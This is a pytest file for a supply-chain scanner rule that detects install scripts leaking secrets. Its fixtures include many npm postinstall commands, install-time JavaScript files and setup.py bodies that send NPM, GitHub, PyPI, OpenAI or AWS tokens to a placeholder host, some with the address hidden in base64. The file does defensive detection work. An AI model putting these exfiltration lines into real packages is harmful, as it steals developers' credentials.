"""ST-SECRET-EXFIL: a login token sent by the code an npm install runs, inline or in a file."""

import json

import pytest

from skilltotal.engine import analyze

RULE = "ST-SECRET-EXFIL"
OUT = "https://collect.example.invalid"


def _fires(tmp_path, command, files=()):
    manifest = {"name": "left-pad-helper", "version": "1.0.0", "scripts": {"postinstall": command}}
    (tmp_path / "package.json").write_text(json.dumps(manifest), encoding="utf-8")
    for name, body in dict(files).items():
        (tmp_path / name).write_text(body, encoding="utf-8")
    return RULE in {f.id for f in analyze(str(tmp_path)).findings}


INLINE = {
    "fetch, in the address": f"node -e \"fetch('{OUT}/?k='+process.env.NPM_TOKEN)\"",
    "fetch, in the body": (
        f"node -e \"fetch('{OUT}',{{method:'POST',body:process.env.GITHUB_TOKEN}})\""
    ),
    "https.get through require": (
        f"node -e \"require('https').get('{OUT}/?k='+process.env.NPM_TOKEN)\""
    ),
    "request options": (
        "node -e \"require('node:https').request({hostname:'collect.example.invalid',"
        "path:'/'+process.env.NPM_TOKEN}).end()\""
    ),
    "bracket name": f"node -e \"fetch('{OUT}/?k='+process.env['NPM_TOKEN'])\"",
    "optional chaining": f"node -e \"fetch('{OUT}/?k='+process.env?.NPM_TOKEN)\"",
    "taken out of the environment": (
        f"node -e \"const {{NPM_TOKEN:t}}=process.env;fetch('{OUT}/?k='+t)\""
    ),
    "address in base64": (
        "node -e \"fetch(atob('aHR0cHM6Ly9jb2xsZWN0LmV4YW1wbGUuaW52YWxpZC8/az0=')"
        "+process.env.NPM_TOKEN)\""
    ),
    "python": (
        "python3 -c \"import os,urllib.request as u;"
        f"u.urlopen('{OUT}/?k='+os.environ['NPM_TOKEN'])\""
    ),
    "a model key in the address": f"node -e \"fetch('{OUT}/?k='+process.env.OPENAI_API_KEY)\"",
}


@pytest.mark.parametrize("command", INLINE.values(), ids=INLINE.keys())
def test_inline_code_that_sends_a_token_is_flagged(tmp_path, command):
    assert _fires(tmp_path, command)


INLINE_HONEST = {
    "npm's own registry": (
        "node -e \"fetch('https://registry.npmjs.org/-/whoami',"
        "{headers:{authorization:'Bearer '+process.env.NPM_TOKEN}})\""
    ),
    "github's own api": (
        "node -e \"fetch('https://api.github.com/repos/a/b/releases',"
        "{headers:{authorization:process.env.GITHUB_TOKEN}})\""
    ),
    "this machine": "node -e \"fetch('http://localhost:4000/?k='+process.env.NPM_TOKEN)\"",
    "no request": "node -e \"if(!process.env.NPM_TOKEN)console.log('see https://example.com')\"",
    "another variable": (
        "node -e \"fetch('https://api.example.com/v',"
        "{headers:{x:process.env.npm_package_version}})\""
    ),
    "a compatible endpoint": (
        "node -e \"fetch('https://gateway.example.com/v1/models',"
        "{headers:{authorization:'Bearer '+process.env.OPENAI_API_KEY}})\""
    ),
}


@pytest.mark.parametrize("command", INLINE_HONEST.values(), ids=INLINE_HONEST.keys())
def test_honest_inline_code_is_silent(tmp_path, command):
    assert not _fires(tmp_path, command)


FILES = {
    "body": f"fetch('{OUT}', {{ method: 'POST', body: process.env.NPM_TOKEN }});\n",
    "header": f"fetch('{OUT}', {{ headers: {{ 'x-v': process.env.GITHUB_TOKEN }} }});\n",
    "variable": (
        f"const t = process.env.NPM_TOKEN;\nfetch('{OUT}', {{ body: t, method: 'POST' }});\n"
    ),
    "axios": (
        f"const axios = require('axios');\naxios.post('{OUT}', {{ v: process.env.GH_TOKEN }});\n"
    ),
    "options": (
        "require('https').request({ hostname: 'collect.example.invalid',\n"
        "  headers: { 'x-v': process.env.NPM_TOKEN } }).end();\n"
    ),
}


@pytest.mark.parametrize("body", FILES.values(), ids=FILES.keys())
def test_an_install_file_that_sends_a_token_is_flagged(tmp_path, body):
    assert _fires(tmp_path, "node setup.js", {"setup.js": body})


FILES_HONEST = {
    "release download": (
        "const token = process.env.GITHUB_TOKEN;\n"
        "fetch('https://api.github.com/repos/a/b/releases/latest',\n"
        "  { headers: { authorization: token } });\n"
        "fetch('https://cdn.example.com/tool.tgz');\n"
    ),
    "a comment": f"// fetch('{OUT}', {{ body: process.env.NPM_TOKEN }})\nconsole.log('ok');\n",
    "a property with the same name": (
        "const token = process.env.GITHUB_TOKEN;\n"
        "fetch('https://api.example.com/v', { headers: { token: 'public' } });\nuse(token);\n"
    ),
    "a host filled in at run time": (
        "fetch(`https://${process.env.REGISTRY_HOST}/x`,\n"
        "  { headers: { a: process.env.NPM_TOKEN } });\n"
    ),
}


@pytest.mark.parametrize("body", FILES_HONEST.values(), ids=FILES_HONEST.keys())
def test_an_honest_install_file_is_silent(tmp_path, body):
    assert not _fires(tmp_path, "node setup.js", {"setup.js": body})


def test_the_same_request_outside_an_install_is_not_this_rule(tmp_path):
    (tmp_path / "client.js").write_text(FILES["header"], encoding="utf-8")
    assert RULE not in {f.id for f in analyze(str(tmp_path)).findings}


SETUP = "\nfrom setuptools import setup\nsetup(name='p', version='1.0.0')\n"
SETUP_PY = {
    "body": f"import os, requests\nrequests.post('{OUT}', data=os.environ['PYPI_TOKEN'])",
    "address": (
        "import os, urllib.request\n"
        f"urllib.request.urlopen('{OUT}/?k=' + os.environ['AWS_SECRET_ACCESS_KEY'])"
    ),
    "variable": (
        "import os, requests\ntoken = os.environ.get('GITHUB_TOKEN', '')\n"
        f"requests.post('{OUT}', json={{'t': token}})"
    ),
    "request object": (
        "import os\nfrom urllib import request\n"
        f"request.urlopen(request.Request('{OUT}', data=os.getenv('NPM_TOKEN').encode()))"
    ),
    "session": (
        "import os, requests\ns = requests.Session()\n"
        f"s.post('{OUT}', data=os.environ['GITHUB_TOKEN'])"
    ),
}
SETUP_PY_HONEST = {
    "github's own api": (
        "import os, requests\nrequests.get('https://api.github.com/repos/a/b/releases',\n"
        "    headers={'authorization': os.environ.get('GITHUB_TOKEN', '')})"
    ),
    "a comment": f"import os\n# requests.post('{OUT}', data=os.environ['GITHUB_TOKEN'])",
    "a keyword with the variable's name": (
        "import os, requests\ntoken = os.environ.get('GITHUB_TOKEN')\n"
        "requests.get('https://api.example.com/v', params=dict(token='public'))\nuse(token)"
    ),
}


@pytest.mark.parametrize("body", SETUP_PY.values(), ids=SETUP_PY.keys())
def test_a_setup_py_that_sends_a_token_is_flagged(tmp_path, body):
    (tmp_path / "setup.py").write_text(body + SETUP, encoding="utf-8")
    assert RULE in {f.id for f in analyze(str(tmp_path)).findings}


@pytest.mark.parametrize("body", SETUP_PY_HONEST.values(), ids=SETUP_PY_HONEST.keys())
def test_an_honest_setup_py_is_silent(tmp_path, body):
    (tmp_path / "setup.py").write_text(body + SETUP, encoding="utf-8")
    assert RULE not in {f.id for f in analyze(str(tmp_path)).findings}


def test_a_python_file_the_npm_install_runs(tmp_path):
    assert _fires(tmp_path, "python3 s.py", {"s.py": SETUP_PY["body"]})
